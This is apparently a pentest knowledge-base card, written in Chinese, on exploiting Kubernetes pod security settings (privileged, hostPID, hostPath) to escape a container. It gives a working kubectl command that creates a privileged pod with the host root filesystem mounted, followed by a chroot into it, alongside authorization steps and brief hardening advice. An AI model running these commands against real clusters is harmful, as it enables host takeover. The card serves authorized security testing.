---
title: "Kubernetes：Pod 安全策略面（利用）"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "kubernetes,pod,安全策略面,利用,next-gen,cloud,k8s-pod-security-attack,md,｜云安全·攻击利用阶段｜privileged,hostpid,hostpath,三大逃逸向量审计,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/k8s-pod-security-attack.md"
---

# Kubernetes：Pod 安全策略面（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：privileged/hostPID/hostPath 三大逃逸向量审计 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
kubectl run p --image=nginx --privileged --overrides='{"spec":{"hostPID":true,"containers":[{"name":"p","image":"nginx","securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'  # 特权 pod(授权)
kubectl exec p -- chroot /host sh -c 'id'
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：k8s
- 用 skill_search 检索：pod-security
- 用 skill_search 检索：利用
